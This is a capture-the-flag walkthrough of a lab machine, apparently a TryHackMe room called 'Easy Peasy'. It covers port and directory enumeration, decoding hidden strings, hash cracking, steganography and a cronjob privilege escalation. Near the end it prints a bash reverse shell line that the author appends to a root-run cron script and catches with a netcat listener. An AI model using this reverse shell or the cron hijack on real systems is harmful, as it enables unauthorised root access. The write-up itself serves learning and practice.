 # Easy Peasy 

## Task 1: Enumeration through Nmap

#### Q: How many ports are open? 
A: 3

How I got there: 
```bash 
nmap -sC -sV -sS -p- 10.65.161.140

Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-29 01:51 UTC
Nmap scan report for ip-10-65-161-140.ec2.internal (10.65.161.140)
Host is up (0.00038s latency).
Not shown: 65532 closed tcp ports (reset)
PORT      STATE SERVICE VERSION
80/tcp    open  http    nginx 1.16.1
|_http-title: Welcome to nginx!
| http-robots.txt: 1 disallowed entry 
|_/
|_http-server-header: nginx/1.16.1
6498/tcp  open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 30:4a:2b:22:ac:d9:56:09:f2:da:12:20:57:f4:6c:d4 (RSA)
|   256 bf:86:c9:c7:b7:ef:8c:8b:b9:94:ae:01:88:c0:85:4d (ECDSA)
|_  256 a1:72:ef:6c:81:29:13:ef:5a:6c:24:03:4c:fe:3d:0b (ED25519)
65524/tcp open  http    Apache httpd 2.4.43 ((Ubuntu))
|_http-server-header: Apache/2.4.43 (Ubuntu)
|_http-title: Apache2 Debian Default Page: It works
| http-robots.txt: 1 disallowed entry 
|_/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 14.28 seconds

```

#### Q: What is the version of nginx?
A: 1.16.1

#### Q: What is running on the highest port?
A: Apache 



## Task 2: Compromising the machine

Provided with the rockyou.txt wordlist. <br />


#### Q: Using GoBuster, find flag 1.
A: fl**{f1***_****}

```bash
dirb http://10.65.148.10:80

-----------------
DIRB v2.22    
By The Dark Raver
-----------------

START_TIME: Sun Nov 29 07:21:41 2026
URL_BASE: http://10.65.148.10:80/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt

-----------------

GENERATED WORDS: 4612                                                          

---- Scanning URL: http://10.65.148.10:80/ ----
==> DIRECTORY: http://10.65.148.10:80/hidden/                                                                         
+ http://10.65.148.10:80/index.html (CODE:200|SIZE:612)                                                               
+ http://10.65.148.10:80/robots.txt (CODE:200|SIZE:43)                                                                
                                                                                                                      
---- Entering directory: http://10.65.148.10:80/hidden/ ----
+ http://10.65.148.10:80/hidden/index.html (CODE:200|SIZE:390)                                                        
==> DIRECTORY: http://10.65.148.10:80/hidden/whatever/                                                                
                                                                                                                      
---- Entering directory: http://10.65.148.10:80/hidden/whatever/ ----
+ http://10.65.148.10:80/hidden/whatever/index.html (CODE:200|SIZE:435)                                               
                                                                                                                      
-----------------
END_TIME: Sun Nov 29 07:21:46 2026
DOWNLOADED: 13836 - FOUND: 4
```
<br />

 Pulling up http://10.65.148.10:80/hidden/whatever/index.html in FireFox, the Response showed: 
```html
 <p hidden>ZmxhZ*******************</p>
```


Ran it through CyberChef with the "From Base64" encoding: 
```bash 
fl**{f1***_****}
```
<br /><br />



#### Q: flag 2?
A:  flag{xx_xxxxxd_****}


```bash
#-v for verbose mode to see HTTP status codes along with any paths: 
gobuster dir -w /usr/share/wordlists/dirb/common.txt -u http://10.65.161.140 -v | less
#returned mostly (Status: 404) but also these: 
^MESC[2KFound: /index.html           (Status: 200) [Size: 10818]
#...
^MESC[2KFound: /robots.txt           (Status: 200) [Size: 153]
#...
^MESC[2KFound: /server-status        (Status: 403) [Size: 281]
```

Ran a curl request for robots.txt and saw an allowed User-Agent: 
```bash
curl -s http://10.65.161.140:65524/robots.txt 

User-Agent:* Disallow:/ 
Robots Not Allowed 
User-Agent:a18672860d0510e5ab6699730763b250 
Allow:/ 
This Flag Can Enter But Only This Flag No More Exceptions
```

The User-Agent string value looks like an MD5 or MD4 hash - a18672860d0510e5ab6699730763b250.
```bash 
hashcat -m 0 -a 0 hash_flag2.txt # MD5 
john --format=Raw-MD5 --wordlist=/usr/share/wordlists/rockyou.txt hash_flag2.txt 
```
<br />





#### Q: Crack the hash with easypeasy.txt, What is the flag 3?
A: flag{9fdafb**************************}

Using the User-Agent to try the /index.html page on Apache: 
```bash 
curl -s -A 'a18672860d0510e5ab6699730763b250' http://10.65.161.140:65524/

#...
    Apache 2 It Works For Me
	<p hidden>its encoded with ba....:ObsJmP173N2X6dOrAgEAL0Vu</p>
#...
  Fl4g 3 : flag{9fdafb**************************}
```
<br />



#### Q: What is the hidden directory?
A: /n0th1ng3ls3m4tt3r

CyberChef "From Base62" encoding seems to decode ```ba....:ObsJmP173N2X6dOrAgEAL0Vu``` 
```bash 
/n0th1ng3ls3m4tt3r
```
<img src="images/task2_f1_base62.png" width="800" /><br /><br />


```bash
#trying the above Base32 decoded value as a hidden directory:  
curl -s -A 'a18672860d0510e5ab6699730763b250' http://10.65.161.140:65524/n0th1ng3ls3m4tt3r


# the IP of the Lab Machine changed from 10.65.161.140 to 10.65.172.110 after a restart:  
<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>301 Moved Permanently</title>
</head><body>
<h1>Moved Permanently</h1>
<p>The document has moved <a href="http://10.65.172.110:65524/n0th1ng3ls3m4tt3r/">here</a>.</p>
<hr>
<address>Apache/2.4.43 (Ubuntu) Server at 10.65.172.110 Port 65524</address>
</body></html>

#trying the page again: http://10.65.172.110:65524/n0th1ng3ls3m4tt3r/: 
curl -s -A 'a18672860d0510e5ab6699730763b250' http://10.65.172.110:65524/n0th1ng3ls3m4tt3r/
<html>
<head>
<title>random title</title>
<style>
	body {
	background-image: url("https://cdn.pixabay.com/photo/2018/01/26/21/20/matrix-3109795_960_720.jpg");
	background-color:black;
	}
</style>
</head>
<body>
<center>
<img src="binarycodepixabay.jpg" width="140px" height="140px"/>
<p>940d71e8655ac41efb5f8ab850668505b86dd64186a66e57d1483e7f5fe6fd81</p>
</center>
</body>
</html>
```
<img src="images/task2_hash_hidden_dir.png" width="800" /><br />



#### Q: Using the wordlist that provided to you in this task crack the hash, what is the password?
A: mypas***************


Grabbed the hash from the above hidden path's HTML source code and tried running it through Hashcat: 
```bash 
echo '940d71e8655ac41efb5f8ab850668505b86dd64186a66e57d1483e7f5fe6fd81' > hash_flag1.txt

# hashcat -m 1470 -a 0 hash_flag1.txt /usr/share/wordlists/rockyou.txt --status
# #...
# Session..........: hashcat                                
# Status...........: Exhausted
# Hash.Mode........: 1470 (sha256(utf16le($pass)))
# Hash.Target......: 940d71e8655ac41efb5f8ab850668505b86dd64186a66e57d14...e6fd81
# #...

# hashcat -m 20800 -a 0 hash_flag1.txt /usr/share/wordlists/rockyou.txt --status
# #...
# Session..........: hashcat                                
# Status...........: Exhausted
# #...

# hashcat -m 1400 -a 0 hash_flag1.txt /usr/share/wordlists/rockyou.txt --status
# #...
# Session..........: hashcat                                
# Status...........: Exhausted
# Hash.Mode........: 1400 (SHA2-256)


# hashcat -m 6900 -a 0 hash_flag1.txt /usr/share/wordlists/rockyou.txt --status
# Session..........: hashcat                                
# Status...........: Exhausted
# Hash.Mode........: 6900 (GOST R 34.11-94)

#Tried formats: 
"--format=gost" 
"--format=HAVAL-256-3" 
"--format=Panama" 
"--format=po" 
"--format=Raw-Keccak-256" 
"--format=Raw-SHA256" 
"--format=skein-256" 
"--format=Raw-SM3" 
"--format=Snefru-256" 
"--format=Stribog-256"
```

Tried finding the easypeasy wordlist on AttackBox, but didn't see it. Eventually, used https://md5hashing.net with 
Gost algorithm to decode the hash 940d71e8655ac41efb5f8ab850668505b86dd64186a66e57d1483e7f5fe6fd81. 

P.S. Prior to opening the url, ran md5hashing.net through urlscan.io and VirusTotal.com, just to be sure. 
<br />



#### Q: What is the password to login to the machine via SSH?
A: iconver********************


<img src="images/task2_binarycodepixabay.png" width="800" /><br />
http://10.65.172.110:65524/n0th1ng3ls3m4tt3r/binarycodepixabay.jpg visual 
reveals a binary number: ```10011010010000001010``` - not sure this'll be useful yet <br />


Downloaded binarycodepixabay.jpg to the AttackBox and tried inspecting it with steghide: 
```bash 
steghide extract -sf binarycodepixabay.jpg
Enter passphrase: mypas*************** 
wrote extracted data to "secrettext.txt".

cat secrettext.txt 
username:boring
password:
01101001 01100011 ******** ******** ******** ******** ******** ******** ******** ******** 01101101 01111001 01110000 01100001 ******** ******** ******** ******** 01110010 01100100 01110100 ******** 01100010 01101001 01101110 01100001 01110010 ********
```
Used CyberChef's Data format > "From Binary" recipe to convert the above binary value to plain text. 
<br/>




#### Q: What is the user flag?
A: flag{n0**************}


```bash
ssh -p 6498 boring@10.65.169.214
#...
boring@10.65.169.214's password: 
#...
ls -la
total 40
drwxr-xr-x 5 boring boring 4096 Jun 15  2020 .
drwxr-xr-x 3 root   root   4096 Jun 14  2020 ..
-rw------- 1 boring boring    2 Nov 29 17:52 .bash_history
-rw-r--r-- 1 boring boring  220 Jun 14  2020 .bash_logout
-rw-r--r-- 1 boring boring 3130 Jun 15  2020 .bashrc
drwx------ 2 boring boring 4096 Jun 14  2020 .cache
drwx------ 3 boring boring 4096 Jun 14  2020 .gnupg
drwxrwxr-x 3 boring boring 4096 Jun 14  2020 .local
-rw-r--r-- 1 boring boring  807 Jun 14  2020 .profile
-rw-r--r-- 1 boring boring   83 Jun 14  2020 user.txt

cat user.txt
User Flag But It Seems Wrong Like It`s Rotated Or Something
synt{a0**************}

```

"unrotated" this key using CyberChef - synt{a0jvgf33zfa0ez4y}. Used "ROT13" recipe (after searching "rotate") in CyberChef's top left search box:   
flag{n0**************}
<br /><br />



#### Q: What is the root flag?
A: flag{63a9f0**************************}


The description of the room at the top of the page mentions "a vulnerable cronjob", so it made sense to examine /etc/: 

```bash 
boring@kral4-PC:/$ cd /etc
boring@kral4-PC:/etc$ cat crontab
#...
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# m h dom mon dow user	command
17 *	* * *	root    cd / && run-parts --report /etc/cron.hourly
25 6	* * *	root	test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6	* * 7	root	test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6	1 * *	root	test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
#
* *    * * *   root    cd /var/www/ && sudo bash .mysecretcronjob.sh
```
cron jobs file (crontab) revealed that the lower-priveleged user "boring" is able to run .mysecretcronjob.sh with elevated sudo priveleges. 

```bash 
boring@kral4-PC:/etc$ cd /var/www/
boring@kral4-PC:/var/www$ ls -la
total 16
drwxr-xr-x  3 root   root   4096 Jun 15  2020 .
drwxr-xr-x 14 root   root   4096 Jun 13  2020 ..
drwxr-xr-x  4 root   root   4096 Jun 15  2020 html
-rwxr-xr-x  1 boring boring   33 Jun 14  2020 .mysecretcronjob.sh
boring@kral4-PC:/var/www$ cat .mysecretcronjob.sh 
#!/bin/bash
# i will run as root
```
The "-rwxr-xr-x" permissions for .mysecretcronjob.sh show that anyone (user, group AND others) can exectute the file "x". Furthermore, the "user" has write access as well. 

Started netcat lister in a separate Terminal tab on AttackBox: 
```bash 
nc -lvnp 9876 
```

Searched up "bash + reverse shell" and found this command: 
```bash 
bash -i >& /dev/tcp/THM-CTF-AtkBox-IP/PORT-AtkBox-is-listening-on 0>&1   
#bash -i >& /dev/tcp/10.65.75.101/9876 0>&1
```

Back on the target Lab Machine via SSH, appended the above line to the .mysecretcronjob.sh file referenced in the crontab file: 
```bash 
boring@kral4-PC:/var/www$ echo "bash -i >& /dev/tcp/10.65.75.101/9876 0>&1" >> .mysecretcronjob.sh 
boring@kral4-PC:/var/www$ cat .mysecretcronjob.sh 
#!/bin/bash
# i will run as root
bash -i >& /dev/tcp/10.65.75.101/9876 0>&1
```

Switched to my nc listener on the AttackBox machine: 
```bash 
#//root@19.65.75.101:/ # nc -lvnp 9876 
root@kral4-PC:/# cd /root
root@kral4-PC:~# ls -la
total 40
drwx------  5 root root 4096 Jun 15  2020 .
drwxr-xr-x 23 root root 4096 Jun 15  2020 ..
-rw-------  1 root root    2 Nov 30 11:57 .bash_history
-rw-r--r--  1 root root 3136 Jun 15  2020 .bashrc
drwx------  2 root root 4096 Jun 13  2020 .cache
drwx------  3 root root 4096 Jun 13  2020 .gnupg
drwxr-xr-x  3 root root 4096 Jun 13  2020 .local
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
-rw-r--r--  1 root root   39 Jun 15  2020 .root.txt
-rw-r--r--  1 root root   66 Jun 14  2020 .selected_editor
root@kral4-PC:~# cat  .root.txt

flag{63a9f0**************************}
```

## Conclusion 

Encoding != Encryption;  
Unlisted directories == can be found via enumeration;   
Hidden tags / Comments in code containing hashes, creds == bad;  
Loose / Misconfigured permissions == bad; 























